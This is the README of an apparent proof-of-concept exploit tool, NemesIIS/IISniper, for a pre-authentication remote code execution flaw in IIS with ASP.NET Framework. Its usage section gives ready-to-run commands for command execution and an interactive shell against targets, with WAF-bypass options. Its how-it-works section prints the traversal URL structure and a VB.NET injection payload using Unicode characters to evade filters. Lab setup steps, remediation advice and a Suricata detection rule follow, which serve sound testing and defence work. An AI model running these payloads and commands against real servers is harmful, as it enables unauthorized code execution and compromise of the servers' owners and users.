<p align="center">
  <img src="banner.jpg" alt="NemesIIS Banner" width="100%">
</p>

<p align="center">
  <strong>Pre-Authenticated Remote Code Execution for IIS + ASP.NET Framework</strong><br>
  <code>CVE-2026-142748</code>
</p>

<p align="center">
  <a href="#features">Features</a> •
  <a href="#installation">Installation</a> •
  <a href="#usage">Usage</a> •
  <a href="#how-it-works">How It Works</a> •
  <a href="#detection">Detection</a> •
  <a href="#lab">Lab</a> •
  <a href="#developers">Developers</a> •
  <a href="#disclaimer">Disclaimer</a>
</p>

---

## Overview

**NemesIIS** is a proof-of-concept exploit tool for **CVE-2026-142748**, a pre-authenticated remote code execution vulnerability affecting IIS servers running ASP.NET Framework. The vulnerability allows unauthenticated attackers to execute arbitrary VB.NET code by exploiting path traversal to WinSxS directories containing ASP.NET web administration components.

### Key Characteristics

| Property | Value |
|----------|-------|
| **CVE** | CVE-2026-142748 |
| **Type** | Pre-Auth RCE |
| **Target** | IIS + ASP.NET Framework |
| **Auth Required** | None |
| **Impact** | Critical |

---

## Features

- **Pre-authenticated exploitation** — No credentials required
- **Multiple detection modes** — Body-based and header-based markers
- **WinSxS path scanning** — Automatic enumeration of ASP.NET component paths
- **WAF bypass techniques** — Unicode encoding, raw sockets, path variations
- **Interactive shell** — Command execution when WAF permits
- **Verbose output** — Detailed response analysis for verification
- **JSON export** — Machine-readable results for automation

---

## Installation

### Requirements

- Python 3.8+
- No external dependencies (stdlib only)

### Quick Start

```bash
# Clone the repository
git clone https://github.com/ynsmroztas/IISniper.git
cd IISniper

# Run against a target
python3 iisniper.py -u https://target.com --body --raw -v

# Or install it: copies the tool to /opt/iisniper and links it into PREFIX/bin
# (PREFIX=/usr puts the link in /usr/bin on Linux; /usr/bin is read-only on
# macOS, so the default /usr/local/bin is used there)
sudo ./install.sh
iisniper -u https://target.com --body --raw -v
```

---

## Usage

### Basic Detection

```bash
# Body-based detection (recommended)
python3 iisniper.py -u https://target.com --body --raw -v

# Header-based detection
python3 iisniper.py -u https://target.com --raw -v

# Full scan with all WinSxS paths
python3 iisniper.py -u https://target.com --body --raw --scan -v
```

### Command Execution

```bash
# Single command
python3 iisniper.py -u https://target.com --body --raw --cmd "whoami"

# Interactive shell (if vulnerable)
python3 iisniper.py -u https://target.com --body --raw --shell
```

### Options

```
usage: iisniper.py [-h] -u URL [--timeout TIMEOUT] [--verify] [--json]
                   [--walkout WALKOUT] [--scan] [--bypass] [-v] [--body]
                   [--raw] [--cmd CMD] [--shell] [--proxy PROXY]
                   [--base-path BASE_PATH] [--winsxs-file WINSXS_FILE]
                   [--dry-run] [--nonce NONCE]

NemesIIS (CVE-2026-142748) — Pre-Auth RCE for IIS + ASP.NET Framework

options:
  -u, --url URL         Target base URL (its path, e.g. /owa, is the application root)
  --timeout TIMEOUT     Request timeout (default: 20)
  --verify              Verify TLS cert
  --json                Output results as JSON
  --walkout N           /.../ segments used to leave the web root (default 8; raise only for roots deeper than 8 levels)
  --scan                Scan all WinSxS paths
  --bypass              Try quote/sep/token variants and all WinSxS paths
  -v, --verbose         Verbose output
  --body                Use body-based detection (dinosn style)
  --raw                 Use raw sockets
  --cmd CMD             Execute single command
  --shell               Interactive shell if vulnerable
  --proxy HOST:PORT     HTTP proxy (HTTPS goes through CONNECT)
  --base-path PATH      Application root instead of the path in --url, e.g. /owa
  --winsxs-file FILE    Custom WinSxS candidates file ('#' starts a comment)
  --dry-run             Print requests without sending
  --nonce TEXT          Fixed nonce for the check request (reproducibility)
```

### More Examples

```bash
# Exchange /owa: the path of the URL is used as the application root
python3 iisniper.py -u https://mail.target.com/owa --body --raw --scan -v

# Through an HTTP proxy such as Burp
python3 iisniper.py -u https://target.com --body --raw --proxy 127.0.0.1:8080 -v

# Show the requests that would be sent
python3 iisniper.py -u https://target.com --body --dry-run --cmd whoami
```

---

## How It Works

### Vulnerability Mechanism

CVE-2026-142748 exploits a path traversal vulnerability in ASP.NET Framework applications. The attack chain:

1. **Token Injection** — `/(X(A))/` cookieless session token bypasses routing
2. **Path Traversal** — `/.../...` sequences traverse to WinSxS directories
3. **Payload Injection** — VB.NET code injected into URL path
4. **Code Execution** — Payload executes in `Shared Sub New()` during page compilation

### Payload Structure

```
/(X(A))/{encoded-vb}/.../.../.../Windows/WinSxS/{dir}/default.aspx/{pad}/..?\..\..\..?x
```

### Detection Payload (VB.NET)

```vb
",1)
#If P=0
End Sub
Shared Sub New
Dim r=HttpContext.Current.Response
r.Write("NEMESIIS-R")
r.Write("CE:")
r.Write(System.Environment.MachineName)
r.Flush
r.End
End Sub
Sub R(__ctrl)
#Const P=1
#EndIf
```

> **Note:** Quotation marks use U+201D (`"`) and line separators use U+2028 to evade WAF filters.

---

## Detection

### Successful Exploitation

A vulnerable target returns:

```
NEMESIIS-RCE:<hostname>
```

Example:
```
╭─────────────────────────────────────
│  VULNERABLE
│  NEMESIIS-RCE:WEB-SRV-01
│  winsxs: x86_netfx4-aspnet_webadmin_b03f5f7f11d50…
╰─────────────────────────────────────
```

### WAF in Front of the Target

When a WAF answers with a block page instead of letting the request through, the tool reports
that instead of `Not vulnerable`, because nothing was learned about the target itself:

```
╭─ Blocked by WAF (5 block pages)
│  the exploit did not reach the target; patch status unknown
╰─
```

With `--json` the count is in the `waf_blocked` field. Verify the patch level out-of-band in that case.

### Indicators

| Indicator | Meaning |
|-----------|---------|
| `NEMESIIS-RCE:<hostname>` | Confirmed RCE, hostname retrieved |
| `Blocked by WAF (N block pages)` | A WAF answered for the target; no conclusion about the patch status |
| HTTP 200 + short body | Payload executed |
| HTTP 400 | Request filtered/blocked |
| HTTP 404 | Path not found or patched |
| ASP.NET Runtime Error | Payload rejected |

---

## WinSxS Paths

The tool includes known WinSxS directory names for ASP.NET web administration components:

```
x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515
x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b
x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_ef68d661186ea5c4
x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_e43af07bbe6f8f08
x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_5c076eac410995cb
```

Use `--scan` to test all paths. With `--scan` or `--bypass`, the tool also tries the `ASP.NETWebAdminFiles/default.aspx` copies under `C:\Windows\Microsoft.NET\Framework[64]` (`v2.0.50727` and `v4.0.30319`).

---

## Lab

The `lab/` directory provides isolated, reproducible test environments running an unpatched IIS + ASP.NET 4.x stack (pre-December 2026 `.NET Framework` builds) on **macOS**, **Linux**, and **Windows**. See [lab/LAB.md](lab/LAB.md) for the full lab specification and verification criteria.

All setups automatically verify `System.Web.dll` patch status, check IIS/ASP.NET 4.x readiness (`HTTP 200`, no `web.config` override), and write discovered WinSxS `aspnet_webadmin` directories to `winsxs-lab.txt`.

<p align="center">
  <img src="lab/lab-demo.jpg" alt="IISniper Lab Demo Output" width="100%">
</p>

### macOS (`lab/macos/`)

Uses native Homebrew **QEMU** by default (`LAB_BACKEND=qemu`) with unattended installation via [lab/Autounattend.xml](lab/Autounattend.xml) and WinRM provisioning. If no local disk or `LAB_ISO` is supplied, `./lab.sh qemu` automatically downloads the official Windows Server Evaluation ISO (resumable, cached under `storage/iso/`).

```bash
# Requirements
brew install qemu
pip install pywinrm

# 1. Download ISO (or pass LAB_ISO=/path/to/server.iso), create disk, and start unattended install
cd lab/macos
./lab.sh qemu

# 2. Once WinRM responds on 127.0.0.1:15997/wsman (HTTP 405), install IIS + ASP.NET 4.x and verify
./lab.sh provision

# 3. Restart without install media and with restrict=off (enables QEMU gateway 10.0.2.2)
./lab.sh down && ./lab.sh qemu

# Status, verification, logs, and teardown
./lab.sh status
./lab.sh check
./lab.sh logs
./lab.sh down          # add --purge to remove VM disk and metadata
```

Alternative macOS backends:
- **Docker (`dockurr/windows`, `KVM=N`):** `./lab/macos/lab.sh docker-up`
- **VMware Fusion / UTM / Parallels:** Install a pre-December 2026 Windows VM and run [lab/macos/oem/setup.ps1](lab/macos/oem/setup.ps1) in an elevated PowerShell prompt.

See [lab/macos/README.md](lab/macos/README.md) for details.

### Linux (`lab/linux/`)

Supports native **QEMU/KVM** unattended installation (matching [lab/LAB.md](lab/LAB.md)) or **Docker** (`dockurr/windows` with KVM).

```bash
# Requirements (QEMU/KVM)
sudo apt install qemu-kvm genisoimage
pip install pywinrm

# 1. Start unattended install (auto-downloads Windows Server Evaluation ISO if LAB_ISO is omitted)
cd lab/linux
./lab.sh qemu

# 2. Provision IIS + ASP.NET 4.x over WinRM and verify
./lab.sh provision

# 3. Restart without install media and with restrict=off
./lab.sh down && ./lab.sh qemu
```

Or run via Docker + KVM:

```bash
./lab/linux/lab.sh docker-up
./lab/linux/lab.sh status
./lab/linux/lab.sh down      # add --purge to remove VM disk
```

See [lab/linux/README.md](lab/linux/README.md) for details.

### Windows (`lab/windows/` and `lab/lab.sh`)

Runs **native Windows Containers** (`mcr.microsoft.com/windows/servercore/iis:20261110-windowsservercore-ltsc2019` by default) with `IIS-ASPNET45` enabled. Requires Docker Desktop for Windows switched to **Windows containers** mode or Docker Engine on Windows Server.

```powershell
# PowerShell (recommended)
.\lab\windows\lab.ps1 up
.\lab\windows\lab.ps1 status
.\lab\windows\lab.ps1 logs
.\lab\windows\lab.ps1 down       # add -Purge to remove the built image
```

```bash
# Git Bash / MSYS2
./lab/windows/lab.sh up          # or ./lab/lab.sh up
./lab/windows/lab.sh status
./lab/windows/lab.sh down --purge
```

See [lab/windows/README.md](lab/windows/README.md) for details.

### Common Lab Environment Variables

| Variable | Default | Description |
|----------|---------|-------------|
| `LAB_OS` | `2025` (VM) / `ltsc2019` (Windows container) | Windows Server edition (`2025`, `2022`, `2019`, `2016` or `ltsc2019`, `ltsc2022`, `ltsc2025`) |
| `LAB_ISO` | *(auto-download)* | Path to a local Windows Server Evaluation ISO for QEMU mode |
| `LAB_PASS` | `LabPass123!` | Administrator password for unattended install and WinRM provisioning |
| `LAB_PORT` | `8080` (`18287` Linux QEMU) | Host HTTP port mapped to IIS port 80 (auto-picks next free port if busy on macOS/Windows) |
| `LAB_WINRM_PORT` | `15997` | Host WinRM port mapped to guest TCP 5985 (QEMU mode) |
| `LAB_BIND` | `0.0.0.0` | Host interface to bind HTTP on (set `127.0.0.1` to restrict to localhost) |
| `LAB_RAM` / `LAB_CPUS` / `LAB_DISK` | `4G` / `4` / `60G` | VM resource sizing (QEMU / Docker VM) |
| `LAB_DISPLAY` | `cocoa` (macOS) | QEMU display mode: `cocoa`, `vnc`, or `none` |

> **Security notice:** The lab runs an intentionally unpatched IIS instance. HTTP binds to `0.0.0.0` by default (override with `LAB_BIND=127.0.0.1` for localhost-only) while WinRM/RDP/VNC remain on `127.0.0.1` — keep it on isolated or controlled test/VPN networks only.

---

## Remediation

### For Defenders

1. **Patch** — Apply Microsoft security updates for ASP.NET Framework
2. **Request Filtering** — Block suspicious URL patterns in IIS:
   - `/(X(` token patterns
   - Excessive `.../` sequences
   - WinSxS path references
3. **WAF Rules** — Detect Unicode evasion characters:
   - U+201D, U+201C (quotation marks)
   - U+2028, U+2029 (line separators)
4. **Upgrade** — Migrate to ASP.NET Core (not affected)

### Detection Signatures

```
# Suricata/Snort
alert http any any -> any any (msg:"NemesIIS Exploit Attempt"; \
  content:"/(X(A))/"; http_uri; \
  content:"WinSxS"; http_uri; \
  content:"aspnet_webadmin"; http_uri; \
  sid:2026142748; rev:1;)
```

---

## Project Structure

```
IISniper/
├── iisniper.py          # Main exploit tool
├── winsxs.txt           # WinSxS directory candidates
├── install.sh           # Copies the tool to /opt/iisniper and links it into PREFIX/bin
├── lab/
│   ├── LAB.md           # Full lab specification & verification checklist
│   ├── lab-demo.jpg     # Lab verification screenshot
│   ├── Autounattend.xml # Unattended Windows Server installation template
│   ├── Dockerfile       # Unpatched IIS target for Windows containers
│   ├── lab.sh           # Legacy Windows container lab runner
│   ├── scripts/         # WinRM provisioning & verification scripts (iis.ps1, finish.ps1, check.ps1, winrm_exec.py)
│   ├── macos/           # macOS lab (Homebrew QEMU / Docker / OEM setup)
│   ├── linux/           # Linux lab (QEMU/KVM / Docker)
│   └── windows/         # Windows lab (Native Windows Containers, PowerShell & Compose)
├── README.md            # This file
├── banner.jpg           # Repository banner
├── logo.jpg             # Project logo
└── social-preview.jpg   # Social media preview
```

---

## Developers

- **mitsec** — [@ynsmroztas](https://github.com/ynsmroztas) / [Twitter](https://twitter.com/ynsmroztas)
- **Alican Gönüllü** — [@alicangnll](https://github.com/alicangnll)

---

## Disclaimer

> **This tool is provided for authorized security testing and educational purposes only.**

- Only use against systems you own or have explicit permission to test
- Unauthorized access to computer systems is illegal
- The author assumes no liability for misuse
- Always follow responsible disclosure practices

---

## License

MIT License — See [LICENSE](LICENSE) for details.

---

<p align="center">
  <img src="logo.jpg" alt="NemesIIS Logo" width="120">
</p>

<p align="center">
  <sub>NemesIIS • CVE-2026-142748 • Pre-Auth RCE</sub>
</p>
